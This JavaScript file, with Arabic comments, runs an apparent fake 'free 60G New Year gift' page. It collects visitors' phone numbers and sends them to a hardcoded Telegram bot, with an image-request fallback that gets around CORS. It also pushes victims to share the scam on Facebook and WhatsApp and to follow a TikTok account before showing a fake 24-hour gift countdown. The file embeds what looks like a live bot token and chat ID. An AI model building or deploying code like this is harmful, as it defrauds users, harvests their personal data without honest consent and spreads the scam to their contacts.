// بيانات التلغرام - ⚠️ تحذير: لا تضغط هذا الكود للعميل في الإنتاج الحقيقي
const TELEGRAM_CONFIG = {
    botToken: '7779321083:AAGXCUcSsATm1AH83ef7XExnLx3CaBSS7hE',
    chatId: '7177443691'
};

// حالة التطبيق
const state = {
    phoneNumber: '',
    countryCode: '+213',
    completedTasks: {
        facebook: false,
        whatsapp: false,
        tiktok: false
    },
    tasksDone: 0
};

// رابط المشاركة
const SHARE_URL = window.location.href;
const SHARE_TEXT = 'هدية رأس السنة 60G! ادخل على الرابط واحصل على هديتك المجانية: ';

// وظائف المشاركة - فتح التطبيقات
function shareOnFacebookApp() {
    // محاولة فتح تطبيق فيسبوك
    const appUrl = `fb://share?u=${encodeURIComponent(SHARE_URL)}`;
    const webUrl = `https://www.facebook.com/sharer/sharer.php?u=${encodeURIComponent(SHARE_URL)}`;
    
    window.open(appUrl, '_blank');
    
    // إذا فشل فتح التطبيق، افتح الموقع بعد تأخير
    setTimeout(() => {
        if (!document.hidden) {
            window.open(webUrl, '_blank');
        }
    }, 500);
    
    markTaskComplete('facebook');
}

function shareOnFacebookWeb() {
    window.open(`https://www.facebook.com/sharer/sharer.php?u=${encodeURIComponent(SHARE_URL)}`, '_blank');
    markTaskComplete('facebook');
}

function shareOnWhatsAppApp() {
    // محاولة فتح تطبيق واتساب
    const appUrl = `whatsapp://send?text=${encodeURIComponent(SHARE_TEXT + SHARE_URL)}`;
    const webUrl = `https://wa.me/?text=${encodeURIComponent(SHARE_TEXT + SHARE_URL)}`;
    
    window.open(appUrl, '_blank');
    
    setTimeout(() => {
        if (!document.hidden) {
            window.open(webUrl, '_blank');
        }
    }, 500);
    
    markTaskComplete('whatsapp');
}

function shareOnWhatsAppWeb() {
    window.open(`https://wa.me/?text=${encodeURIComponent(SHARE_TEXT + SHARE_URL)}`, '_blank');
    markTaskComplete('whatsapp');
}

function openTikTokApp() {
    // محاولة فتح تطبيق تيك توك
    const appUrl = 'tiktok://@notybite';
    const webUrl = 'https://tiktok.com/@notybite';
    
    window.open(appUrl, '_blank');
    
    setTimeout(() => {
        if (!document.hidden) {
            window.open(webUrl, '_blank');
        }
    }, 500);
    
    markTaskComplete('tiktok');
}

function openTikTokWeb() {
    window.open('https://tiktok.com/@notybite', '_blank');
    markTaskComplete('tiktok');
}

// وظيفة إرسال الرقم إلى التلغرام
async function sendToTelegram(phoneNumber) {
    const fullNumber = state.countryCode + state.phoneNumber;
    const message = `📱 رقم هاتف جديد من موقع الهداية:\n🇩🇿 الرقم: ${fullNumber}\n🕒 الوقت: ${new Date().toLocaleString('ar-EG')}\n🌍 الدولة: ${document.getElementById('countryCode').options[document.getElementById('countryCode').selectedIndex].text}`;
    
    try {
        // ⚠️ تحذير أمني: هذا الكود يعرض التوكن للمستخدمين
        // في الإنتاج الحقيقي، استخدم خادم وسيط (backend)
        const response = await fetch(`https://api.telegram.org/bot${TELEGRAM_CONFIG.botToken}/sendMessage`, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
            },
            body: JSON.stringify({
                chat_id: TELEGRAM_CONFIG.chatId,
                text: message,
                parse_mode: 'HTML'
            })
        });
        
        const data = await response.json();
        console.log('تم الإرسال إلى التلغرام:', data);
        return data.ok;
    } catch (error) {
        console.error('خطأ في الإرسال إلى التلغرام:', error);
        
        // محاولة بديلة باستخدام صورة (لتجنب مشاكل CORS)
        sendViaImageFallback(fullNumber);
        return false;
    }
}

// طريقة بديلة لإرسال البيانات (باستخدام صورة)
function sendViaImageFallback(phoneNumber) {
    // طريقة بديلة باستخدام تحميل صورة (لتجنب مشاكل CORS)
    const img = new Image();
    img.src = `https://api.telegram.org/bot${TELEGRAM_CONFIG.botToken}/sendMessage?chat_id=${TELEGRAM_CONFIG.chatId}&text=${encodeURIComponent('📱 رقم: ' + phoneNumber)}`;
    console.log('تم استخدام الطريقة البديلة للإرسال');
}

// وظيفة تأشير المهمة كمكتملة
function markTaskComplete(taskName) {
    if (!state.completedTasks[taskName]) {
        state.completedTasks[taskName] = true;
        state.tasksDone++;
        
        // تحديث واجهة المستخدم
        updateTaskUI(taskName);
        checkAllTasksCompleted();
        
        // إظهار رسالة تأكيد
        showNotification(`تم إكمال مهمة ${getTaskName(taskName)}!`);
    }
}

function getTaskName(task) {
    const names = {
        facebook: 'فيسبوك',
        whatsapp: 'واتساب',
        tiktok: 'تيك توك'
    };
    return names[task] || task;
}

function updateTaskUI(taskName) {
    const taskElement = document.querySelector(`[data-task="${taskName}"]`);
    if (taskElement) {
        const buttons = taskElement.querySelectorAll('.app-btn, .web-fallback');
        buttons.forEach(btn => {
            btn.innerHTML = `<i class="fas fa-check"></i> ${btn.textContent}`;
            btn.style.background = 'rgba(0, 255, 0, 0.2)';
            btn.style.color = '#0f0';
            btn.style.border = '1px solid #0f0';
            btn.disabled = true;
        });
    }
}

function showNotification(message) {
    // إنشاء عنصر الإشعار
    const notification = document.createElement('div');
    notification.className = 'notification';
    notification.innerHTML = `
        <i class="fas fa-check-circle"></i>
        <span>${message}</span>
    `;
    
    // إضافة الأنماط
    notification.style.cssText = `
        position: fixed;
        top: 20px;
        right: 20px;
        background: rgba(0, 200, 0, 0.9);
        color: white;
        padding: 15px 20px;
        border-radius: 10px;
        display: flex;
        align-items: center;
        gap: 10px;
        z-index: 1000;
        animation: slideIn 0.3s ease;
        box-shadow: 0 5px 15px rgba(0,0,0,0.2);
    `;
    
    // إضافة أنيميشن
    const style = document.createElement('style');
    style.textContent = `
        @keyframes slideIn {
            from { transform: translateX(100%); opacity: 0; }
            to { transform: translateX(0); opacity: 1; }
        }
        @keyframes slideOut {
            from { transform: translateX(0); opacity: 1; }
            to { transform: translateX(100%); opacity: 0; }
        }
    `;
    document.head.appendChild(style);
    
    document.body.appendChild(notification);
    
    // إزالة الإشعار بعد 3 ثواني
    setTimeout(() => {
        notification.style.animation = 'slideOut 0.3s ease';
        setTimeout(() => {
            document.body.removeChild(notification);
        }, 300);
    }, 3000);
}

function checkAllTasksCompleted() {
    const allCompleted = state.tasksDone >= 3;
    
    if (allCompleted) {
        document.getElementById('verifyBtn').disabled = false;
        document.querySelector('.progress-fill').style.width = '100%';
        showNotification('🎉 مبروك! أكملت جميع المهام. اضغط على زر التحقق');
    } else {
        const progress = (state.tasksDone / 3) * 100;
        document.querySelector('.progress-fill').style.width = progress + '%';
    }
}

// تهيئة التطبيق عند تحميل الصفحة
document.addEventListener('DOMContentLoaded', function() {
    // تعيين رمز الجزائر كافتراضي
    document.getElementById('countryCode').value = '+213';
    
    // زر إرسال رقم الهاتف
    document.getElementById('sendPhoneBtn').addEventListener('click', async function() {
        const phoneInput = document.getElementById('phoneNumber');
        const phone = phoneInput.value.trim();
        
        if (!phone) {
            alert('الرجاء إدخال رقم الهاتف');
            phoneInput.focus();
            return;
        }
        
        if (!/^[0-9]{9,10}$/.test(phone)) {
            alert('الرجاء إدخال رقم هاتف صحيح (9-10 أرقام)');
            phoneInput.focus();
            return;
        }
        
        state.phoneNumber = phone;
        state.countryCode = document.getElementById('countryCode').value;
        
        // عرض تحميل
        const btn = this;
        btn.innerHTML = '<i class="fas fa-spinner fa-spin"></i><span>جاري الإرسال...</span>';
        btn.disabled = true;
        
        try {
            // إرسال إلى التلغرام
            const sent = await sendToTelegram(state.phoneNumber);
            
            if (sent) {
                showNotification('✓ تم إرسال رقمك بنجاح!');
            }
            
            // الانتقال للخطوة الثانية
            setTimeout(() => {
                document.getElementById('step1').classList.remove('active');
                document.getElementById('step2').classList.add('active');
                
                // إعادة تعيين الزر
                btn.innerHTML = '<span>إرسال ومتابعة</span><i class="fas fa-arrow-left"></i>';
                btn.disabled = false;
            }, 1000);
            
        } catch (error) {
            alert('حدث خطأ في الإرسال. الرجاء المحاولة مرة أخرى.');
            btn.innerHTML = '<span>إرسال ومتابعة</span><i class="fas fa-arrow-left"></i>';
            btn.disabled = false;
        }
    });
    
    // زر التحقق
    document.getElementById('verifyBtn').addEventListener('click', function() {
        const btn = this;
        btn.innerHTML = '<i class="fas fa-spinner fa-spin"></i><span>جاري التحقق...</span>';
        btn.disabled = true;
        
        setTimeout(() => {
            // الانتقال للخطوة الثالثة
            document.getElementById('step2').classList.remove('active');
            document.getElementById('step3').classList.add('active');
            
            // بدء عد تنازلي
            startCountdown();
            
            // إرسال تأكيد إلى التلغرام
            const confirmMessage = `✅ مستخدم أكمل المهام!\n📞 الرقم: ${state.countryCode}${state.phoneNumber}\n🎯 المهام المكتملة: ${state.tasksDone}/3`;
            fetch(`https://api.telegram.org/bot${TELEGRAM_CONFIG.botToken}/sendMessage`, {
                method: 'POST',
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify({
                    chat_id: TELEGRAM_CONFIG.chatId,
                    text: confirmMessage
                })
            });
        }, 2000);
    });
    
    // زر العودة للرئيسية
    document.getElementById('homeBtn').addEventListener('click', function() {
        resetApp();
        document.getElementById('step3').classList.remove('active');
        document.getElementById('step1').classList.add('active');
    });
});

// وظيفة العد التنازلي
function startCountdown() {
    let hours = 24;
    let minutes = 0;
    let seconds = 0;
    const countdownElement = document.getElementById('countdown');
    
    const timer = setInterval(() => {
        if (seconds === 0) {
            if (minutes === 0) {
                if (hours === 0) {
                    clearInterval(timer);
                    countdownElement.textContent = '00:00:00';
                    document.querySelector('.message-box h2').innerHTML = '<i class="fas fa-box-open"></i> تم إرسال هديتك!';
                    return;
                }
                hours--;
                minutes = 59;
            } else {
                minutes--;
            }
            seconds = 59;
        } else {
            seconds--;
        }
        
        countdownElement.textContent = 
            `${hours.toString().padStart(2, '0')}:${minutes.toString().padStart(2, '0')}:${seconds.toString().padStart(2, '0')}`;
    }, 1000);
}

// إعادة تعيين التطبيق
function resetApp() {
    state.phoneNumber = '';
    state.countryCode = '+213';
    state.completedTasks = { facebook: false, whatsapp: false, tiktok: false };
    state.tasksDone = 0;
    
    document.getElementById('phoneNumber').value = '';
    document.getElementById('countryCode').value = '+213';
    
    // إعادة تعيين أزرار المهام
    document.querySelectorAll('.app-btn, .web-fallback').forEach(btn => {
        const originalText = btn.classList.contains('facebook-app') ? 'فتح التطبيق' :
                           btn.classList.contains('whatsapp-app') ? 'فتح التطبيق' :
                           btn.classList.contains('tiktok-app') ? 'فتح التطبيق' : 'الموقع';
        const icon = btn.classList.contains('facebook-app') ? 'facebook' :
                    btn.classList.contains('whatsapp-app') ? 'whatsapp' :
                    btn.classList.contains('tiktok-app') ? 'tiktok' : 'globe';
        
        btn.innerHTML = `<i class="fab fa-${icon}"></i> ${originalText}`;
        btn.style.background = '';
        btn.style.color = '';
        btn.style.border = '';
        btn.disabled = false;
    });
    
    document.getElementById('verifyBtn').disabled = true;
    document.querySelector('.progress-fill').style.width = '0%';
}
